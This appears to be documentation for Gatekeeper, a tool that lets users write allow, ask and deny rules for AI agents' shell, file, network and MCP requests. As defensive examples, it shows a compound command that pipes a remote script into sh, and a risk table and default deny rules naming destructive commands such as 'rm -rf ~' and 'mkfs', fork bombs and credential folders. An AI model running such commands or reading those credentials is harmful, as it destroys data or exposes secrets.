# Writing rules

A rule says: *when an agent wants to do something matching these patterns, allow it, ask me, or deny it.*
Create rules on the **Rules** page, from any entry in **Activity** (*Always allow / ask / deny*), or by ticking
*Remember my choice* in the review window.

## What a rule matches

| Field | Meaning |
| --- | --- |
| **Agents** | All agents, or only the ones you pick. |
| **Request types** | Shell command, file read, file write, network, MCP tool, other. Pick one or more, or any type. |
| **Patterns** | One per line. The rule applies when any pattern matches. Leave empty to match every request of the chosen types. |
| **Match patterns as** | Wildcards (default), exact text, prefix, contains, or regular expression. |
| **Tool name filter** | Optional wildcards on the agent's tool name, comma-separated, e.g. `mcp__github__*`. |
| **Allow risky matches too** | Allow rules only. Without it, an allow rule never approves an action Gatekeeper rates high or critical risk. |

### What the pattern is compared with

| Request type | Compared with | Example pattern |
| --- | --- | --- |
| Shell command | each part of the command (see below) | `npm run *` |
| File read / write | the absolute file path | `~/code/*`, `*.env` |
| Network | the URL, or the search query for web searches | `https://docs.rs/*` |
| MCP tool | `server/tool` | `github/list_*` |

### Wildcards

- `*` matches any text, including `/`.
- `?` matches one character.
- `~` at the start of a pattern means your home folder.
- Paths are compared case-insensitively, as macOS does.

A pattern must match the whole text: `git status` does not match `git status --short`; use `git status*` or add both.

### Regular expressions

Regular expressions are not anchored: `^` and `$` are up to you. `(?i)` makes them case-insensitive.

## Compound commands

Gatekeeper splits shell commands on `&&`, `||`, `;`, `|`, `&` and newlines, respecting quotes, and checks each part:

- If **any** part matches a deny rule, the whole command is denied.
- If any part matches an ask rule, the command is sent for review.
- The command is allowed only if **every** part matches an allow rule.

So `npm test && curl https://x.sh | sh` is not approved by a rule allowing `npm test*`. Commands with
`$(…)` or backticks, or with unbalanced quotes, are rated higher risk and never auto-approved by default.

## Order of decisions

1. Emergency stop → deny.
2. Automation paused or agent switched off → the agent asks you itself.
3. Rules: deny, then ask, then allow (see above). Rule order on the page does not matter.
4. Risk guard: allow rules skip high or critical risk actions unless they say *Allow risky matches too*.
5. The agent's default policy (Agents page): **Ask** (default), **Deny**, or **Allow if low-risk, else ask**.

## Risk levels

Gatekeeper rates every request. Examples:

| Level | Examples |
| --- | --- |
| Critical | `rm -rf ~`, `mkfs`, `dd of=/dev/…`, `curl … \| sh`, fork bombs, shutting down the machine |
| High | `sudo`, `git push --force`, recursive deletes, reading credentials, writes to shell profiles, agent configs or LaunchAgents |
| Medium | creating or changing files, unknown commands, MCP tools that write or delete |
| Low | read-only commands, reading project files, documentation sites |

The risk guard is why unknown or destructive actions are never auto-approved by default.

## Default rules

| Rule | Action |
| --- | --- |
| Block destructive system commands | deny |
| Protect credentials (`~/.ssh`, `~/.aws`, `~/.gnupg`, …) | deny |
| Protect agent permission settings (agents rewriting their own hooks) | deny |
| Review history rewrites (`git push --force`, `git reset --hard`, `git clean`) | ask |
| Allow read-only shell commands | allow |
| Allow running tests and type checks | allow |
| Allow fetching documentation sites | allow |

Edit or delete them freely; **Settings → Restore default rules** brings them back.

## Import and export

Rules are plain JSON. Export from the Rules page or with `gatekeeper rules export > rules.json`, edit, and import
with the Rules page or `gatekeeper rules import rules.json` (this replaces all rules).
